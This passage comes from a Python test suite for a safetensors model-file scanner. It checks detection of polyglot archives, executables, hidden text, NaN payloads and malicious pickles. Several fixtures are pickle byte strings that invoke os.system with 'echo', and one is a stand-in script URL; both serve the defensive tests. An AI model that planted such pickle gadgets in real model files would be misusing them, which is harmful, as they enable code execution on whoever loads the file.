    # Zstandard FCS bias and checksum availability.
    def zstd_frame(stored_fcs, checksum=False, with_checksum=True, blocks=1):
        desc = 0x20 | 0x40 | (0x04 if checksum else 0)
        fcs = struct.pack("<H", stored_fcs)
        data = b"A" * 300
        if blocks == 1:
            bh = (1 | (len(data) << 3)).to_bytes(3, "little")
            body = bh + data
        else:
            bh = (0 | (0 << 3)).to_bytes(3, "little")
            body = bh * blocks
        tail = b"\0\0\0\0" if (checksum and with_checksum) else b""
        return b"\x28\xb5\x2f\xfd" + bytes([desc]) + fcs + body + tail

    check("zstd two-byte FCS bias is applied", _validate_zstd(zstd_frame(44), 0))
    check("zstd wrong FCS is rejected", not _validate_zstd(zstd_frame(45), 0))
    check("zstd checksum field is required", not _validate_zstd(zstd_frame(44, True, False), 0))
    check("zstd checksum field is accepted", _validate_zstd(zstd_frame(44, True, True), 0))
    zlimits = []
    check(
        "zstd block cap is reported",
        not _validate_zstd(zstd_frame(0, blocks=65), 0, zlimits)
        and "zstandard block cap reached" in zlimits,
    )

    # Mach-O and PE structural negative/positive checks.
    macho_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 24, 0, 0)
    uuid_cmd = struct.pack("<II", 0x1B, 24) + b"\0" * 16
    thin_macho = macho_hdr + uuid_cmd
    check("valid thin Mach-O is accepted", _validate_macho(thin_macho, 0))
    seg_bad = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 8, 0, 0)
    check(
        "Mach-O LC_SEGMENT with cmdsize 8 is rejected",
        not _validate_macho(seg_bad + struct.pack("<II", 1, 8), 0),
    )
    bad_macho_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 16, 0, 0)
    check(
        "Mach-O command sum must match sizeofcmds",
        not _validate_macho(bad_macho_hdr + struct.pack("<II", 0x1B, 24) + b"\0" * 16, 0),
    )
    unaligned_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 25, 0, 0)
    check(
        "Mach-O unaligned command size is rejected",
        not _validate_macho(unaligned_hdr + struct.pack("<II", 0x1B, 25) + b"\0" * 17, 0),
    )
    align4_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 28, 0, 0)
    check(
        "64-bit Mach-O command size must be eight-byte aligned",
        not _validate_macho(align4_hdr + struct.pack("<II", 0x1B, 28) + b"\0" * 20, 0),
    )
    main_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 24, 0, 0)
    check(
        "Mach-O LC_MAIN with 24-byte command is accepted",
        _validate_macho(main_hdr + struct.pack("<IIQQ", 0x80000028, 24, 0, 0), 0),
    )
    vmin_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 16, 0, 0)
    check(
        "Mach-O LC_VERSION_MIN_MACOSX with 16-byte command is accepted",
        _validate_macho(vmin_hdr + struct.pack("<IIII", 0x24, 16, 0, 0), 0),
    )
    note_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 16, 0, 0)
    check(
        "Mach-O LC_NOTE with undersized command is rejected",
        not _validate_macho(note_hdr + struct.pack("<IIII", 0x31, 16, 0, 0), 0),
    )
    seg64 = bytearray(72)
    struct.pack_into("<II", seg64, 0, 0x19, 72)
    struct.pack_into("<I", seg64, 64, 10)
    seg64_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 72, 0, 0)
    check(
        "Mach-O segment section table must fit cmdsize",
        not _validate_macho(seg64_hdr + bytes(seg64), 0),
    )
    bad_pe_zero_sections = bytearray(pe())
    struct.pack_into("<H", bad_pe_zero_sections, 0x80 + 4 + 2, 0)
    check(
        "PE with zero sections is rejected", not _validate_pe_at(bytes(bad_pe_zero_sections), 0x80)
    )

    # Unaligned sparse extents keep numerical element alignment.
    for dtype, fmt, elem in (("F16", "<e", 2), ("F32", "<f", 4), ("F64", "<d", 8)):
        n = 16
        raw = bytearray(elem * n)
        raw[elem : 2 * elem] = struct.pack(fmt, float("nan"))
        upath = make(root, f"unaligned-{dtype}", dtype, [n], bytes(raw))
        uh, ui = read_safetensors(upath)
        real_ranges = wp._allocated_ranges
        try:
            wp._allocated_ranges = lambda fh, start, size: ([(start + 1, size - 1)], "ok")
            ures = inspect_safetensors_payload(upath, uh, ui)
        finally:
            wp._allocated_ranges = real_ranges
        check(
            f"unaligned sparse {dtype} extent keeps element alignment",
            "safetensors-weight-nonfinite" in rules(ures)
            and "sparse element alignment trimmed" in ures["detector_limits"],
        )

    # Lane/bit-plane boundary eligibility records omitted work.
    for n, expected in (
        (63, "bit-plane source too short"),
        (64, "bit-plane source too short"),
        (127, "bit-plane source too short"),
        (128, "bit-plane phase too short"),
        (135, None),
    ):
        raw = struct.pack(f"<{n}f", *([0.5] * n))
        bres = inspect(make(root, f"bp-{n}", "F32", [n], raw))
        if expected:
            check(f"bit-plane boundary {n} records {expected}", expected in bres["detector_limits"])
        else:
            check(
                "bit-plane boundary 135 records no short source/phase",
                "bit-plane source too short" not in bres["detector_limits"]
                and "bit-plane phase too short" not in bres["detector_limits"],
            )

    # Short standalone script URL is found independently of the printable-run floor.
    short_url = b"http://a/x.sh"
    upayload = bytearray(base)
    upayload[1000 : 1000 + len(short_url)] = short_url
    check(
        "short standalone script URL is flagged",
        "safetensors-payload-script"
        in rules(inspect(make(root, "short-url", "F32", [64, 64], bytes(upayload)))),
    )

    # Streaming text state keeps a periodic run split at a non-element boundary periodic.
    tseg = [(0, 64, {"dtype": "F64"})]
    tiss = _Issues()
    tstream = _TextStream(tseg)
    pattern = bytes(range(0x21, 0x29)) * 8
    tstream.feed(pattern[:7], 0, tiss)
    tstream.feed(pattern[7:], 7, tiss)
    tstream.feed(b"\0", len(pattern), tiss)
    check("periodic F64 split across chunks raises no text finding", not tiss.result())
    pseg = [(0, 100, {"dtype": "F32"})]
    piss = _Issues()
    pstream = _TextStream(pseg)
    positive = bytes(0x21 + (i * 13) % 70 for i in range(100))
    pstream.feed(positive[:7], 0, piss)
    pstream.feed(positive[7:], 7, piss)
    pstream.finish(piss)
    pres = piss.result()
    check(
        "nonperiodic split run reports exact offset and dtype severity",
        len(pres) == 1
        and "payload offset 0" in pres[0]["detail"]
        and pres[0]["severity"] == "medium",
    )

    # Fat Mach-O validates each slice's thin header/load commands.
    macho_hdr2 = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, 24, 0, 0)
    thin2 = macho_hdr2 + struct.pack("<II", 0x1B, 24) + b"\0" * 16
    fat_hdr = (
        b"\xca\xfe\xba\xbe"
        + struct.pack(">I", 1)
        + struct.pack(">IIIII", 0x01000007, 3, 32, len(thin2), 2)
    )
    fat_ok = fat_hdr + b"\0" * (32 - len(fat_hdr)) + thin2
    check("valid fat Mach-O slice is accepted", _validate_macho(fat_ok, 0))
    fat_bad_hdr = (
        b"\xca\xfe\xba\xbe" + struct.pack(">I", 1) + struct.pack(">IIIII", 0x01000007, 3, 32, 28, 2)
    )
    fat_bad = fat_bad_hdr + b"\0" * (32 - len(fat_bad_hdr)) + thin2[:28]
    check(
        "fat Mach-O slice with truncated thin header is rejected", not _validate_macho(fat_bad, 0)
    )
    shared_fat = bytearray(0x1000 + len(thin2))
    shared_fat[:4] = b"\xca\xfe\xba\xbe"
    struct.pack_into(">I", shared_fat, 4, 32)
    for i in range(32):
        struct.pack_into(">IIIII", shared_fat, 8 + 20 * i, 0x01000007, 3, 0x1000, len(thin2), 0)
    shared_fat[0x1000 : 0x1000 + len(thin2)] = thin2
    real_thin_macho = wp._validate_macho_thin
    thin_calls = {"n": 0}

    def counting_thin(*args, **kwargs):
        thin_calls["n"] += 1
        return real_thin_macho(*args, **kwargs)

    try:
        wp._validate_macho_thin = counting_thin
        shared_ok = _validate_macho(bytes(shared_fat), 0)
    finally:
        wp._validate_macho_thin = real_thin_macho
    check(
        "overlapping fat Mach-O slices rejected before thin command walk",
        not shared_ok and thin_calls["n"] == 0,
    )
    budget_lim = []
    check(
        "Mach-O command budget exhaustion is recorded",
        not _validate_macho(thin2, 0, budget_lim, True, [0])
        and "Mach-O command budget exhausted" in budget_lim,
    )
    two_slice = bytearray(0x1100 + len(thin2))
    two_slice[:4] = b"\xca\xfe\xba\xbe"
    struct.pack_into(">I", two_slice, 4, 2)
    struct.pack_into(">IIIII", two_slice, 8, 0x01000007, 3, 0x1000, len(thin2), 0)
    struct.pack_into(">IIIII", two_slice, 28, 0x01000007, 3, 0x1100, len(thin2), 0)
    two_slice[0x1000 : 0x1000 + len(thin2)] = thin2
    two_slice[0x1100 : 0x1100 + len(thin2)] = thin2
    check(
        "two disjoint valid fat Mach-O slices are accepted",
        _validate_macho(bytes(two_slice), 0),
    )

    # PE machine/optional-header compatibility and overlapping DOS header.
    pe_base = bytearray(pe())
    struct.pack_into("<H", pe_base, 0x80 + 4, 0x5032)
    check(
        "PE32+ optional header with RISC-V 32 machine is rejected",
        not _validate_pe_at(bytes(pe_base), 0x80),
    )
    pe_bad = bytearray(pe())
    struct.pack_into("<H", pe_bad, 0x80 + 4, 0x1F2)
    struct.pack_into("<H", pe_bad, 0x80 + 24, 0x10B)
    struct.pack_into("<H", pe_bad, 0x80 + 20, 96)
    check("PE machine 0x1F2 is rejected", not _validate_pe_at(bytes(pe_bad), 0x80))
    pe_ppc = bytearray(pe())
    struct.pack_into("<H", pe_ppc, 0x80 + 4, 0x1F1)
    struct.pack_into("<H", pe_ppc, 0x80 + 24, 0x10B)
    struct.pack_into("<H", pe_ppc, 0x80 + 20, 96)
    check("PE32 PowerPC FP machine 0x1F1 is accepted", _validate_pe_at(bytes(pe_ppc), 0x80))
    pe_overlap = bytearray(pe())
    struct.pack_into("<I", pe_overlap, 0x3C, 0)
    pe_overlap[0x60:0x62] = b"MZ"
    struct.pack_into("<I", pe_overlap, 0x9C, 0x20)
    check(
        "PE with overlapping DOS and PE headers is rejected",
        not _validate_pe_at(bytes(pe_overlap), 0x80),
    )

    # Genuine multi-entry ZIP and data-descriptor local header validation.
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.txt", b"hello" * 100)
        zf.writestr("b.txt", b"world" * 100)
    zip_payload = b"\0" * 1000 + zbuf.getvalue()
    zip_res = inspect(make(root, "zip-multi", "U8", [len(zip_payload)], zip_payload))
    check("multi-entry genuine ZIP is validated", "safetensors-polyglot" in rules(zip_res))
    zname = b"a.txt"
    zdata = b"abcd"
    zcrc = zlib.crc32(zdata) & 0xFFFFFFFF
    zlocal = (
        b"PK\x03\x04"
        + struct.pack("<HHHHHIIIHH", 20, 0x08, 0, 0, 0, zcrc, len(zdata), len(zdata), len(zname), 0)
        + zname
        + zdata
    )
    zdesc = b"PK\x07\x08" + struct.pack("<III", zcrc, len(zdata), len(zdata))
    check("ZIP local data descriptor is validated", _validate_zip_local(zlocal + zdesc, 0))
    zzero = (
        b"PK\x03\x04"
        + struct.pack("<HHHHHIIIHH", 20, 0x08, 0, 0, 0, 0, 0, 0, len(zname), 0)
        + zname
    )
    check(
        "ZIP local descriptor with zero sizes is inconclusive",
        _validate_zip_local(zzero + zdesc, 0) is None,
    )
    zero_local_payload = b"\0" * 100 + zzero + zdesc + b"\0" * 100
    zero_local_res = inspect(
        make(root, "zip-zero-local", "U8", [len(zero_local_payload)], zero_local_payload)
    )
    check(
        "zero-size ZIP local descriptor records a detector limitation",
        "ZIP local validation inconclusive" in zero_local_res["detector_limits"],
    )
    zdesc_unsigned = struct.pack("<III", zcrc, len(zdata), len(zdata))
    check(
        "ZIP local unsigned data descriptor is validated",
        _validate_zip_local(zlocal + zdesc_unsigned, 0),
    )
    # Entry cap, overlapping local ranges and negative prefix are rejected explicitly.
    cap_buf = io.BytesIO()
    with zipfile.ZipFile(cap_buf, "w", zipfile.ZIP_STORED) as zf:
        for idx in range(257):
            zf.writestr(f"f{idx}.txt", b"x")
    cap_zip = b"\0" * 1000 + cap_buf.getvalue()
    cap_zip_res = inspect(make(root, "zip-cap", "U8", [len(cap_zip)], cap_zip))
    check(
        "ZIP entry cap is reported",
        "ZIP entry validation cap reached" in cap_zip_res["detector_limits"],
    )
    # Overlap: point the second central entry at the first local header.
    obuf = io.BytesIO()
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", UserWarning)
        with zipfile.ZipFile(obuf, "w", zipfile.ZIP_STORED) as zf:
            zf.writestr("a.txt", b"aaaa")
            zf.writestr("a.txt", b"aaaa")
    odata = obuf.getvalue()
    oeocd = odata.rfind(b"PK\x05\x06")
    _disk, _cdd, _nd, _nt, _cds, _cdo, _com = struct.unpack_from("<HHHHIIH", odata, oeocd + 4)
    check(
        "original multi-entry ZIP central directory validates",
        _validate_zip_central(io.BytesIO(odata), _cdo, _cds, len(odata), oeocd, 0),
    )
    first = _cdo
    nlen = struct.unpack_from("<H", odata, first + 28)[0]
    xlen = struct.unpack_from("<H", odata, first + 30)[0]
    clen = struct.unpack_from("<H", odata, first + 32)[0]
    second = first + 46 + nlen + xlen + clen
    first_loff = struct.unpack_from("<I", odata, first + 42)[0]
    odata_bad = bytearray(odata)
    struct.pack_into("<I", odata_bad, second + 42, first_loff)
    check(
        "overlapping ZIP local ranges are rejected",
        not _validate_zip_central(
            io.BytesIO(bytes(odata_bad)), _cdo, _cds, len(odata_bad), oeocd, 0
        ),
    )
    check(
        "negative ZIP prefix is rejected",
        not _validate_zip_central(
            io.BytesIO(obuf.getvalue()), _cdo, _cds, len(obuf.getvalue()), oeocd, -1
        ),
    )

    # Rejected binary pickle interval suppresses overlapping protocol-0 suffix; standalone INST works.
    overlap = b"\x80\x04\x00cos\nsystem\n(S'echo'\ntR."
    overlap_res = inspect(make(root, "pickle-overlap", "U8", [len(overlap)], overlap))
    check(
        "protocol-0 suffix after rejected prefix remains independently validated",
        rules(overlap_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )
    for gap in (0, 1, 8, 16, 17):
        gap_bytes = b"\x80\x04\x00" + b"\0" * gap + b"cos\nsystem\n(S'echo'\ntR."
        gap_res = inspect(make(root, f"pickle-gap-{gap}", "U8", [len(gap_bytes)], gap_bytes))
        check(
            f"independent protocol-0 stream after {gap}-byte gap is critical",
            rules(gap_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
        )
    inst = b"(S'echo'\nios\nsystem\n."
    inst_res = inspect(make(root, "pickle-inst", "U8", [len(inst)], inst))
    check(
        "standalone protocol-0 INST dangerous global is critical",
        rules(inst_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Dense mixed-dtype tensors: an element straddling the 1 MiB chunk boundary is kept.
    first_len = (1 << 20) - 2
    boundary_payload = bytearray(b"\0" * first_len) + bytearray(
        struct.pack("<2f", float("nan"), 0.5)
    )
    bhdr = {
        "__metadata__": {"format": "pt"},
        "prefix": {"dtype": "U8", "shape": [first_len], "data_offsets": [0, first_len]},
        "w": {"dtype": "F32", "shape": [2], "data_offsets": [first_len, first_len + 8]},
    }
    braw = json.dumps(bhdr).encode()
    bpath = root / "boundary.safetensors"
    bpath.write_bytes(struct.pack("<Q", len(braw)) + braw + bytes(boundary_payload))
    bh, bi = read_safetensors(bpath)
    bres = inspect_safetensors_payload(bpath, bh, bi)
    check(
        "dense F32 element straddling chunk boundary is inspected",
        "safetensors-weight-nonfinite" in rules(bres),
    )

    # A valid data-only pickle ends before an independent protocol-0 stream.
    import pickle as _pickle

    indep = _pickle.dumps({"a": 1}, protocol=4) + b"cos\nsystem\n(S'echo'\ntR."
    indep_res = inspect(make(root, "pickle-indep", "U8", [len(indep)], indep))
    check(
        "independent protocol-0 stream after data-only pickle is critical",
        rules(indep_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # NaN diversity after the first 256 identical mantissas is still counted.
    nan_vals = [struct.unpack("<f", struct.pack("<I", 0x7FC00001))[0]] * 256
    for i in range(16):
        nan_vals.append(struct.unpack("<f", struct.pack("<I", 0x7FC00010 + i))[0])
    nan_raw = struct.pack(f"<{len(nan_vals)}f", *nan_vals)
    nan_res = inspect(make(root, "nan-late-diversity", "F32", [len(nan_vals)], nan_raw))
    check(
        "NaN diversity after first 256 patterns is detected",
        "safetensors-nan-payload" in rules(nan_res),
    )

    # Empty inspection plan (no allocated payload extents) must not crash.
    epath = make(root, "empty-plan", "F32", [64, 64], base)
    eh, ei = read_safetensors(epath)
    real_alloc = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: ([], "ok")
        eres = inspect_safetensors_payload(epath, eh, ei)
    finally:
        wp._allocated_ranges = real_alloc
    check(
        "empty allocated plan is handled without crashing",
        eres["status"] == "ok"
        and not eres["complete"]
        and "sparse payload: no allocated payload bytes" in eres["detector_limits"],
    )

    # Multiple disjoint runs and awkward chunk sizes preserve text findings.
    text_a = bytes(0x21 + (i * 13) % 70 for i in range(80))
    text_b = bytes(0x30 + (i * 17) % 60 for i in range(80))
    multi_text = text_a + b"\0" * 64 + text_b
    with mock.patch.object(wp, "SCAN_CHUNK", 7):
        mtres = inspect(make(root, "multi-text-chunk", "U8", [len(multi_text)], multi_text))
    mt_details = [f["detail"] for f in mtres["findings"] if f["rule"] == "safetensors-payload-text"]
    check(
        "multiple text runs survive awkward chunking",
        any("payload offset 0" in d for d in mt_details)
        and any(f"payload offset {len(text_a) + 64}" in d for d in mt_details),
    )

    # Protocol-0 INST with a long argument finds its mark beyond 512 bytes.
    long_arg = b"a" * 600
    inst_long = b"(S'" + long_arg + b"'\nios\nsystem\n."
    inst_long_res = inspect(make(root, "inst-long", "U8", [len(inst_long)], inst_long))
    check(
        "protocol-0 INST mark is found beyond 512 bytes",
        rules(inst_long_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # STOP-terminated invalid binary pickle does not suppress a following independent protocol-0 stream.
    bad_stop = b"\x80\x04\x8c\x01x\x89." + b"cos\nsystem\n(S'echo'\ntR."
    bad_stop_res = inspect(make(root, "pickle-bad-stop-indep", "U8", [len(bad_stop)], bad_stop))
    check(
        "STOP-terminated rejected pickle leaves independent stream eligible",
        rules(bad_stop_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Capability/hashability regressions for pickle.
    cap_ops = {
        "safe class NEWOBJ allows later dangerous call": [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", "collections"),
            op("SHORT_BINUNICODE", "OrderedDict"),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("NEWOBJ"),
            op("POP"),
        ],
        "NEXT_BUFFER READONLY_BUFFER is not callable": [
            op("PROTO", 4, 0),
            op("NEXT_BUFFER"),
            op("READONLY_BUFFER"),
            op("EMPTY_TUPLE"),
            op("REDUCE"),
            op("POP"),
        ],
        "bytearray read-only view is unhashable": [
            op("PROTO", 4, 0),
            op("EMPTY_DICT"),
            op("BYTEARRAY8"),
            op("READONLY_BUFFER"),
            op("NONE"),
            op("SETITEM"),
            op("POP"),
        ],
        "tuple containing list is unhashable key": [
            op("PROTO", 4, 0),
            op("EMPTY_DICT"),
            op("MARK"),
            op("EMPTY_LIST"),
            op("TUPLE"),
            op("NONE"),
            op("SETITEM"),
            op("POP"),
        ],
    }
    hc, dng, val, _ev = _pickle_analysis(
        cap_ops["safe class NEWOBJ allows later dangerous call"] + tail
    )
    check("safe class NEWOBJ allows later dangerous call", hc and dng and val)
    for label in (
        "NEXT_BUFFER READONLY_BUFFER is not callable",
        "bytearray read-only view is unhashable",
        "tuple containing list is unhashable key",
    ):
        _hc, dng, val, _ev = _pickle_analysis(cap_ops[label] + tail)
        check(f"pickle capability ({label}) blocks critical", not dng and not val)
    # BUILD on an unclassified global is ambiguous, not critical.
    build_global = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "collections"),
        op("SHORT_BINUNICODE", "OrderedDict"),
        op("STACK_GLOBAL"),
        op("NONE"),
        op("BUILD"),
        op("POP"),
    ]
    _hc, dng, val, _ev = _pickle_analysis(build_global + tail)
    check("BUILD on global is downgraded to ambiguous", not dng and not val)

    # Long periodic prefix followed by meaningful text/base64 still reports.
    lseg = [(0, 6000, {"dtype": "F32"})]
    liss = _Issues()
    lstream = _TextStream(lseg)
    lstream.feed(b" " * 4096 + positive, 0, liss)
    lstream.finish(liss)
    check(
        "long periodic prefix does not hide later text",
        any("printable run" in f["detail"] for f in liss.result()),
    )
    biss = _Issues()
    bstream = _TextStream(lseg)
    b64 = (
        b"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk=" * 2
    )
    bstream.feed(b" " * 4096 + b64, 0, biss)
    bstream.finish(biss)
    check(
        "long periodic prefix does not hide later base64",
        any("base64-like" in f["detail"] for f in biss.result()),
    )

    # Early malformed pickle in a 64 KiB window is not reported as truncation.
    malformed = b"\x80\x04\x8c\x02ab\xff" + b"\0" * 70000
    mlim: list[str] = []
    _classify_pickle_detail(malformed, 0, [200000], mlim)
    check("early malformed pickle is not input truncation", "pickle input truncated" not in mlim)

    # Production decoding stops requesting opcodes after irreversible invalidity.
    real_genops = wp.pickletools.genops
    yielded = []

    def counting_genops(data):
        for op in real_genops(data):
            yielded.append(op[0].name)
            yield op

    early_invalid = b"\x80\x040" + b"N" * 5000 + b"."
    with mock.patch.object(wp.pickletools, "genops", side_effect=counting_genops):
        _classify_pickle_detail(early_invalid, 0, [200000], [])
    check(
        "production pickle decoding stops early after invalid stack op (bounded fallback)",
        len(yielded) == 2 + 4096,
    )

    # Oversized Mach-O command table records a cap limit.
    cap_hdr = b"\xcf\xfa\xed\xfe" + struct.pack(
        "<IIIIIII", 0x01000007, 3, 2, 1, (1 << 20) + 8, 0, 0
    )
    mlim2: list[str] = []
    check(
        "oversized Mach-O command table records cap limit",
        not _validate_macho(cap_hdr, 0, mlim2) and "Mach-O command table exceeds cap" in mlim2,
    )

    # Sidecar safety: exclusive creation, existing file, symlink, oversized, malformed, FIFO.
    side_model = make(root, "side-model", "U8", [16], b"\0" * 16)
    side_path = rfetch2._header_only_sidecar(side_model)
    side_path.write_text("existing", encoding="utf-8")
    rfetch2._mark_header_only(side_model, side_model.stat())
    side_st = side_model.stat()
    check(
        "stale sidecar is atomically replaced",
        side_path.read_text(encoding="utf-8") == f"{side_st.st_size}:{side_st.st_mtime_ns}",
    )
    side_path.unlink()
    target = root / "side-target"
    target.write_text("target", encoding="utf-8")
    side_path.symlink_to(target)
    check("sidecar symlink is not read", rfetch2._read_sidecar(side_model) is None)
    rfetch2._mark_header_only(side_model, side_model.stat())
    check(
        "sidecar symlink target is not overwritten", target.read_text(encoding="utf-8") == "target"
    )
    side_path.unlink()
    side_path.write_bytes(b"x" * 200)
    check("oversized sidecar is rejected", rfetch2._read_sidecar(side_model) is None)
    side_path.write_bytes(b"\xff\xfe")
    check("malformed UTF-8 sidecar is rejected", rfetch2._read_sidecar(side_model) is None)
    side_path.unlink()
    if hasattr(os, "mkfifo"):
        os.mkfifo(side_path)
        check(
            "FIFO sidecar is rejected without blocking", rfetch2._read_sidecar(side_model) is None
        )
        side_path.unlink()

    # Continuous base64 run periodic for 4096 bytes then nonperiodic is reported.
    ciss = _Issues()
    cstream = _TextStream([(0, 5000, {"dtype": "F32"})])
    cdata = b"QUJD" * 1024 + b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" * 3
    cstream.feed(cdata[:4096], 0, ciss)
    cstream.feed(cdata[4096:], 4096, ciss)
    cstream.finish(ciss)
    check(
        "base64 periodicity tracks beyond first 4096 bytes",
        any("base64-like" in f["detail"] for f in ciss.result()),
    )

    # Disjoint allocated extents each ending in a printable run finalize independently.
    dpath = root / "disjoint-text.safetensors"
    dpayload = bytearray(4096)
    dtext_a = bytes(0x21 + (i * 13) % 70 for i in range(80))
    dtext_b = bytes(0x30 + (i * 17) % 60 for i in range(80))
    dpayload[0:80] = dtext_a
    dpayload[2048:2128] = dtext_b
    dhdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [4096], "data_offsets": [0, 4096]},
    }
    draw = json.dumps(dhdr).encode()
    dpath.write_bytes(struct.pack("<Q", len(draw)) + draw + bytes(dpayload))
    dh, di = read_safetensors(dpath)
    real_ranges_d = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start, start + 80), (start + 2048, start + 2128)],
            "ok",
        )
        dres = inspect_safetensors_payload(dpath, dh, di)
    finally:
        wp._allocated_ranges = real_ranges_d
    ddetails = [f["detail"] for f in dres["findings"] if f["rule"] == "safetensors-payload-text"]
    check(
        "disjoint physical runs finalize text independently",
        any("payload offset 0" in d for d in ddetails)
        and any("payload offset 2048" in d for d in ddetails),
    )

    # Exact-identifier class capability tests.
    def global_ops(module, name):
        return [
            op("PROTO", 4, 0),
            op("SHORT_BINUNICODE", module),
            op("SHORT_BINUNICODE", name),
            op("STACK_GLOBAL"),
            op("EMPTY_TUPLE"),
            op("NEWOBJ"),
            op("POP"),
        ]

    hc, dng, val, _ev = _pickle_analysis(global_ops("builtins", "dict") + tail)
    check(
        "known builtins class NEWOBJ is valid and allows later dangerous call", val and hc and dng
    )
    _hc, dng, val, _ev = _pickle_analysis(global_ops("builtins", "len") + tail)
    check("known builtins function NEWOBJ is invalid", not val and not dng)
    _hc, dng, val, _ev = _pickle_analysis(global_ops("collections", "namedtuple") + tail)
    check("unknown collections function NEWOBJ is ambiguous", not val and not dng)

    # Mach-O minimum-minus-one/exact tests and command count cap.
    for cmd_id, good_size, bad_size in (
        (0x80000035, 32, 24),
        (0x80000028, 24, 16),
        (0x24, 16, 8),
    ):
        ghdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, good_size, 0, 0)
        bhdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 1, bad_size, 0, 0)
        check(
            f"Mach-O command {cmd_id:#x} exact size accepted",
            _validate_macho(
                ghdr + struct.pack("<II", cmd_id, good_size) + b"\0" * (good_size - 8), 0
            ),
        )
        check(
            f"Mach-O command {cmd_id:#x} undersized rejected",
            not _validate_macho(
                bhdr + struct.pack("<II", cmd_id, bad_size) + b"\0" * (bad_size - 8), 0
            ),
        )
    ncmds_hdr = b"\xcf\xfa\xed\xfe" + struct.pack("<IIIIIII", 0x01000007, 3, 2, 5000, 24, 0, 0)
    nlim: list[str] = []
    check(
        "Mach-O command count cap is recorded",
        not _validate_macho(ncmds_hdr + struct.pack("<II", 0x1B, 24) + b"\0" * 16, 0, nlim)
        and "Mach-O command count cap reached" in nlim,
    )

    # Early semantic pickle rejection leaves a following independent stream critical.
    sem_bad = b"\x80\x040." + b"cos\nsystem\n(S'echo'\ntR."
    sem_res = inspect(make(root, "pickle-sem-bad-indep", "U8", [len(sem_bad)], sem_bad))
    check(
        "early semantic rejection leaves independent protocol-0 stream critical",
        rules(sem_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Truncation classification: invalid opcode at 64 KiB boundary is not truncation;
    # a length-prefixed argument cut by the ceiling is.
    invalid_at_end = b"\x80\x04\x8e" + struct.pack("<Q", 65524) + b"a" * 65524 + b"\xff"
    ilim: list[str] = []
    _kind, _ev, _valid, iconsumed, _rej, _stop, _match = _classify_pickle_detail(
        invalid_at_end, 0, [200000], ilim
    )
    check(
        "invalid opcode at 64 KiB boundary is not truncation",
        "pickle input truncated" not in ilim and iconsumed >= 65535,
    )
    truncated_arg = b"\x80\x04\x8e" + struct.pack("<Q", 70000) + b"\0" * 70000
    tlim: list[str] = []
    _classify_pickle_detail(truncated_arg, 0, [200000], tlim)
    check("length-prefixed argument cut at ceiling is truncation", "pickle input truncated" in tlim)

    # An earlier independent protocol-0 pickle before INST does not hide the target.
    prior_pickle = b"(dp0\nS'a'\np1\nI1\ns."
    inst_after = prior_pickle + b"(S'echo'\nios\nsystem\n."
    inst_after_res = inspect(make(root, "inst-after-pickle", "U8", [len(inst_after)], inst_after))
    check(
        "INST target after preceding independent pickle is critical",
        rules(inst_after_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

    # Repeated carry windows do not re-charge a completed candidate's validator budget.
    zl_name = b"a.txt"
    zl_data = b"abcd"
    zl_crc = zlib.crc32(zl_data) & 0xFFFFFFFF
    zlocal_valid = (
        b"PK\x03\x04"
        + struct.pack(
            "<HHHHHIIIHH", 20, 0, 0, 0, 0, zl_crc, len(zl_data), len(zl_data), len(zl_name), 0
        )
        + zl_name
        + zl_data
    )
    carry_payload = zlocal_valid + b"\0" * 200
    real_zip_local = wp._validate_zip_local
    zip_calls = []
    with (
        mock.patch.object(wp, "SCAN_CHUNK", 64),
        mock.patch.object(
            wp,
            "_validate_zip_local",
            side_effect=lambda *a, **k: (zip_calls.append(1), real_zip_local(*a, **k))[1],
        ),
    ):
        inspect(make(root, "carry-budget", "U8", [len(carry_payload)], carry_payload))
    check("carry windows validate completed candidate once", len(zip_calls) == 1)

    # Decoder failure followed later by an independent stream remains eligible.
    dec_bad = b"\x80\x04\xff" + b"\0" * 32 + b"cos\nsystem\n(S'echo'\ntR."
    dec_bad_res = inspect(make(root, "pickle-dec-bad-indep", "U8", [len(dec_bad)], dec_bad))
    check(
        "decoder failure leaves later independent protocol-0 stream critical",
        rules(dec_bad_res).get("safetensors-payload-pickle", {}).get("severity") == "critical",
    )

